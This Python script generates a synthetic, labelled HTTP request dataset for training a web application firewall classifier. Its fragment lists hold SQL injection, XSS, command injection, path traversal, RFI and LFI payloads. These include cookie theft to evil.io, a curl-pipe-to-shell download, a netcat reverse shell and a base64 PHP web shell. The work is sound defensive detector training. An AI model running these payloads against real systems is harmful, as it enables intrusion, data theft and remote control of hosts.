"""
datasets/generate_synthetic_dataset.py

Generates an original, synthetic, labelled HTTP request dataset used to
train SentinelAI-WAF's classifier. This does NOT copy any rows, payloads,
or structure from CSIC 2010 / CICIDS / ECML-PKDD -- it procedurally builds
requests from small building blocks (benign phrases, attack fragments,
mutation operators) so the resulting dataset is original while still being
representative of the eight traffic classes the model needs to learn.

Run directly:
    python -m datasets.generate_synthetic_dataset
"""

from __future__ import annotations

import csv
import random
from pathlib import Path
from typing import Callable, Dict, List, Tuple

random.seed(1337)

OUTPUT_PATH = Path(__file__).resolve().parent / "synthetic_requests.csv"

BENIGN_PATHS = [
    "/", "/home", "/products", "/products/42", "/cart", "/checkout",
    "/api/v1/users/17", "/api/v1/orders", "/search", "/about", "/contact",
    "/blog/posts/2024-annual-review", "/static/app.css", "/img/logo.png",
    "/account/settings", "/account/profile", "/api/v1/products?page=2",
]
BENIGN_PARAMS = [
    "q=running+shoes", "page=2&limit=20", "id=17", "sort=price_asc",
    "category=electronics", "lang=en", "ref=newsletter", "utm_source=google",
    "session=8f14e45fceea167a5a36dedd4bea2543", "user=jane.doe",
]
BENIGN_BODIES = [
    '{"name": "Jane Doe", "email": "jane@example.com"}',
    '{"quantity": 2, "product_id": 42}',
    "name=John&surname=Smith&age=29",
    '{"comment": "Great product, fast shipping!"}',
    "",
]

SQLI_FRAGMENTS = [
    "' OR '1'='1", "1' UNION SELECT username, password FROM users--",
    "admin'--", "1; DROP TABLE users;", "' OR SLEEP(5)--",
    "1 AND 1=CONVERT(int, (SELECT @@version))", "' OR 1=1#",
    "UNION SELECT NULL, NULL, NULL--", "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
]

XSS_FRAGMENTS = [
    "<script>alert(document.cookie)</script>", "<img src=x onerror=alert(1)>",
    "\"><svg onload=alert(1)>", "javascript:alert('xss')",
    "<iframe src=javascript:alert(1)>", "<body onload=alert('xss')>",
    "<script>fetch('//evil.io/'+document.cookie)</script>",
]

CMD_FRAGMENTS = [
    "; cat /etc/passwd", "| whoami", "&& curl http://evil.io/x.sh | sh",
    "`id`", "$(reboot)", "; nc -e /bin/sh 10.0.0.1 4444", "|| ping -c 5 127.0.0.1",
]

TRAVERSAL_FRAGMENTS = [
    "../../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd", "....//....//boot.ini",
    "/var/www/../../etc/shadow",
]

RFI_FRAGMENTS = [
    "http://evil.io/shell.txt", "https://raw.githubusercontent.com/x/payload.php",
    "ftp://malicious.net/backdoor.php", "//evil.io/shell.php",
]

LFI_FRAGMENTS = [
    "php://filter/convert.base64-encode/resource=config",
    "/proc/self/environ", "file:///etc/passwd", "expect://id",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
]

SCANNER_USER_AGENTS = [
    "sqlmap/1.7", "Nikto/2.5.0", "Nmap Scripting Engine", "python-requests/2.31 (bot)",
    "Gobuster/3.6", "dirb 2.22", "Wfuzz/3.1", "Masscan",
]


def _rand_choice(options: List[str]) -> str:
    return random.choice(options)


BROWSER_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) Mobile/15E148",
]

# Real browsers/clients send a variable number of headers. We model that
# explicitly here so `header_count` becomes an informative, non-constant
# feature instead of an accidental constant the model could overfit to.
EXTRA_HEADER_POOL = [
    ("Accept", "text/html,application/xhtml+xml"),
    ("Accept-Language", "en-US,en;q=0.9"),
    ("Accept-Encoding", "gzip, deflate, br"),
    ("Referer", "https://example.com/"),
    ("Connection", "keep-alive"),
    ("Cache-Control", "no-cache"),
    ("X-Requested-With", "XMLHttpRequest"),
]


def _random_headers(user_agent: str, min_extra: int, max_extra: int) -> Dict[str, str]:
    headers = {"User-Agent": user_agent} if user_agent else {}
    n_extra = random.randint(min_extra, max_extra)
    for key, value in random.sample(EXTRA_HEADER_POOL, k=min(n_extra, len(EXTRA_HEADER_POOL))):
        headers[key] = value
    return headers


def build_benign() -> Dict[str, str]:
    headers = _random_headers(_rand_choice(BROWSER_USER_AGENTS), min_extra=2, max_extra=6)
    return {
        "method": random.choice(["GET", "GET", "GET", "POST"]),
        "path": _rand_choice(BENIGN_PATHS),
        "query_string": _rand_choice(BENIGN_PARAMS) if random.random() > 0.4 else "",
        "body": _rand_choice(BENIGN_BODIES),
        "header_count": len(headers),
        "user_agent": headers.get("User-Agent", ""),
        "label": "benign",
    }


def _build_attack(fragments: List[str], label: str, in_query: bool = True) -> Dict[str, str]:
    payload = _rand_choice(fragments)
    base_path = _rand_choice(BENIGN_PATHS)
    query = f"id={payload}" if in_query else ""
    body = "" if in_query else f'{{"input": "{payload}"}}'
    # Attack tooling / scripted clients typically send far fewer headers
    # than a full browser -- but not zero, and not perfectly constant.
    headers = _random_headers("python-requests/2.31", min_extra=0, max_extra=2)
    return {
        "method": random.choice(["GET", "POST"]),
        "path": base_path,
        "query_string": query,
        "body": body,
        "header_count": len(headers),
        "user_agent": headers.get("User-Agent", ""),
        "label": label,
    }


def build_sqli() -> Dict[str, str]:
    return _build_attack(SQLI_FRAGMENTS, "sql_injection", in_query=random.random() > 0.5)


def build_xss() -> Dict[str, str]:
    return _build_attack(XSS_FRAGMENTS, "xss", in_query=random.random() > 0.5)


def build_cmd() -> Dict[str, str]:
    return _build_attack(CMD_FRAGMENTS, "command_injection", in_query=random.random() > 0.5)


def build_traversal() -> Dict[str, str]:
    return _build_attack(TRAVERSAL_FRAGMENTS, "path_traversal", in_query=True)


def build_rfi() -> Dict[str, str]:
    row = _build_attack(RFI_FRAGMENTS, "rfi", in_query=True)
    row["path"] = "/api/v1/import"
    return row


def build_lfi() -> Dict[str, str]:
    row = _build_attack(LFI_FRAGMENTS, "lfi", in_query=True)
    row["path"] = "/download"
    return row


def build_scanner() -> Dict[str, str]:
    path = random.choice(["/wp-admin", "/.env", "/phpmyadmin", "/admin/config.php",
                           "/.git/config", "/backup.zip", "/shell.php", "/xmlrpc.php"])
    user_agent = _rand_choice(SCANNER_USER_AGENTS)
    headers = _random_headers(user_agent, min_extra=0, max_extra=1)
    return {
        "method": random.choice(["GET", "HEAD", "OPTIONS"]),
        "path": path,
        "query_string": "",
        "body": "",
        "header_count": len(headers),
        "user_agent": user_agent,
        "label": "scanner_bot",
    }


GENERATORS: List[Tuple[Callable[[], Dict[str, str]], int]] = [
    (build_benign, 1400),
    (build_sqli, 350),
    (build_xss, 350),
    (build_cmd, 300),
    (build_traversal, 300),
    (build_rfi, 220),
    (build_lfi, 220),
    (build_scanner, 300),
]


def generate_dataset() -> List[Dict[str, str]]:
    rows: List[Dict[str, str]] = []
    for generator, count in GENERATORS:
        for _ in range(count):
            rows.append(generator())
    random.shuffle(rows)
    return rows


def write_csv(rows: List[Dict[str, str]], path: Path = OUTPUT_PATH) -> None:
    fieldnames = ["method", "path", "query_string", "body", "header_count", "user_agent", "label"]
    with open(path, "w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(fh, fieldnames=fieldnames)
        writer.writeheader()
        writer.writerows(rows)


def main() -> None:
    rows = generate_dataset()
    write_csv(rows)
    print(f"Wrote {len(rows)} synthetic requests to {OUTPUT_PATH}")


if __name__ == "__main__":
    main()
